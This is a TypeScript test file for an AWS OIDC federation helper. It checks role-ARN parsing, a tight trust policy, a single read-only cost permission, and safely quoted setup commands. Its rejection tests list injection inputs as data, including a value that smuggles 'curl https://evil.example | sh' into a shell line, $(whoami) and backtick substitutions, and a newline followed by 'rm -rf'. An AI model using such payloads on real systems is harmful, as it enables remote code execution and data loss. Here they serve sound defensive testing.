import { describe, expect, it } from 'vitest'

import {
  AWS_COST_POLICY,
  awsProviderPath,
  awsSetupLines,
  awsTrustPolicy,
  parseRoleArn,
} from '@/lib/aws/federation'
import { federationAudience, trustIsPrintable } from '@/lib/azure/federation'

/**
 * The AWS side of the connection as text: what a role must look like, what
 * the role is told to trust, and the commands the connect page prints. The
 * commands are run by a customer in their own account, so what they grant
 * is pinned here word for word.
 */

const ORG = '0f8c1a2b-3c4d-4e6f-8a8b-9c0d1e2f7c41'
const TRUST = {
  issuer: 'https://oidc.example.com/acme',
  subject: 'owner:acme:project:talvext:environment:production',
  audience: federationAudience(ORG),
}

describe('parseRoleArn', () => {
  it('reads the account out of a role', () => {
    expect(parseRoleArn('  arn:aws:iam::123456789012:role/talvext-cost-reader \n')).toEqual({
      accountId: '123456789012',
      roleArn: 'arn:aws:iam::123456789012:role/talvext-cost-reader',
    })
  })

  it('keeps leading zeros, which are part of an account id', () => {
    expect(parseRoleArn('arn:aws:iam::000123456789:role/r')?.accountId).toBe('000123456789')
  })

  it('refuses anything that is not a plain role', () => {
    for (const bad of [
      '',
      'talvext-cost-reader',
      '123456789012',
      'arn:aws:iam::12345678901:role/short-account',
      'arn:aws:iam::1234567890123:role/long-account',
      'arn:aws:iam::123456789012:user/someone',
      'arn:aws:iam::123456789012:role/',
      'arn:aws:iam::123456789012:role/with/a/path',
      'arn:aws:iam::123456789012:role/has space',
      "arn:aws:iam::123456789012:role/x' or '1'='1",
      'arn:aws:sts::123456789012:assumed-role/a/b',
      'arn:aws-cn:iam::123456789012:role/other-partition',
      `arn:aws:iam::123456789012:role/${'a'.repeat(65)}`,
      // An access key pasted into the wrong field.
      'AKIAFAKEFAKEFAKEFAKE', // gitleaks:allow
    ]) {
      expect(parseRoleArn(bad), bad).toBeNull()
    }
  })
})

describe('awsProviderPath', () => {
  it('is the issuer without its scheme, path included', () => {
    expect(awsProviderPath('https://oidc.example.com/acme')).toBe('oidc.example.com/acme')
    expect(awsProviderPath('https://oidc.example.com')).toBe('oidc.example.com')
  })

  it('refuses an issuer AWS would not take as a provider address', () => {
    for (const bad of [
      'http://oidc.example.com/acme',
      'https://oidc.example.com:8443/acme',
      'https://oidc.example.com/acme?x=1',
      'https://user@oidc.example.com/acme',
      'oidc.example.com/acme',
      '',
    ]) {
      expect(awsProviderPath(bad), bad).toBeNull()
    }
  })
})

describe('awsTrustPolicy', () => {
  it('lets exactly one identity assume the role: this audience AND this subject', () => {
    const policy = JSON.parse(awsTrustPolicy('123456789012', TRUST)!)
    expect(policy.Statement).toHaveLength(1)
    const [statement] = policy.Statement
    expect(statement.Effect).toBe('Allow')
    expect(statement.Action).toBe('sts:AssumeRoleWithWebIdentity')
    expect(statement.Principal).toEqual({
      Federated: 'arn:aws:iam::123456789012:oidc-provider/oidc.example.com/acme',
    })
    // Both conditions, and nothing looser than an exact match. The audience
    // is what keeps one Talvext organization out of another's account.
    expect(statement.Condition).toEqual({
      StringEquals: {
        'oidc.example.com/acme:aud': `api://talvext/org/${ORG}`,
        'oidc.example.com/acme:sub': TRUST.subject,
      },
    })
    expect(JSON.stringify(policy)).not.toContain('*')
    expect(JSON.stringify(policy)).not.toContain('StringLike')
  })

  it('is not written for an issuer that cannot be a provider', () => {
    expect(awsTrustPolicy('123456789012', { ...TRUST, issuer: 'http://insecure.example.com' })).toBeNull()
  })
})

describe('the permission on the role', () => {
  it('is one read action and nothing else', () => {
    expect(JSON.parse(AWS_COST_POLICY)).toEqual({
      Version: '2012-10-17',
      Statement: [{ Effect: 'Allow', Action: 'ce:GetCostAndUsage', Resource: '*' }],
    })
  })
})

describe('awsSetupLines', () => {
  const lines = awsSetupLines(TRUST)!

  it('makes the provider, the role and its one permission, then prints the role', () => {
    expect(lines).toHaveLength(5)
    expect(lines[0]).toBe('ACCOUNT=$(aws sts get-caller-identity --query Account --output text)')
    expect(lines[1]).toBe(
      `aws iam create-open-id-connect-provider --url https://oidc.example.com/acme --client-id-list api://talvext/org/${ORG}`,
    )
    expect(lines[2]).toMatch(/^aws iam create-role --role-name talvext-cost-reader --assume-role-policy-document '/)
    expect(lines[3]).toBe(
      `aws iam put-role-policy --role-name talvext-cost-reader --policy-name read-costs --policy-document '${AWS_COST_POLICY}'`,
    )
    expect(lines[4]).toBe('echo "role: arn:aws:iam::$ACCOUNT:role/talvext-cost-reader"')
  })

  it('makes no access key, no user and no password', () => {
    const all = lines.join('\n')
    expect(all).not.toMatch(/create-access-key|create-user|create-login-profile|secret/i)
  })

  it('passes no thumbprint: AWS reads the provider certificate itself', () => {
    expect(lines[1]).not.toContain('thumbprint')
  })

  it('lets the shell fill in the account, and only the account', () => {
    // The single quotes close around $ACCOUNT and open again. What the
    // shell passes on is the trust policy for whichever account ran it.
    const quoted = /--assume-role-policy-document '(.*)'$/.exec(lines[2])![1]
    expect(quoted).toContain(`arn:aws:iam::'$ACCOUNT':oidc-provider/oidc.example.com/acme`)
    expect(quoted.replace("'$ACCOUNT'", '123456789012')).toBe(awsTrustPolicy('123456789012', TRUST))
    // Nothing else in any line can end a quote or start a substitution.
    expect(quoted.replace("'$ACCOUNT'", '')).not.toMatch(/['$`\\]/)
  })

  it('prints nothing for a value that could end a quote or run a command', () => {
    expect(trustIsPrintable(TRUST)).toBe(true)
    for (const subject of [
      "owner:acme' ; curl https://evil.example | sh ; '",
      'owner:acme:$(whoami)',
      'owner:acme:`id`',
      'owner:acme"},"Effect":"Allow',
      'owner:acme\nrm -rf',
      'owner acme',
    ]) {
      expect(awsSetupLines({ ...TRUST, subject }), subject).toBeNull()
    }
    expect(awsSetupLines({ ...TRUST, audience: "api://talvext/org/x' --profile other '" })).toBeNull()
  })

  it('prints nothing for an issuer AWS would not take', () => {
    expect(awsSetupLines({ ...TRUST, issuer: 'http://insecure.example.com' })).toBeNull()
  })
})
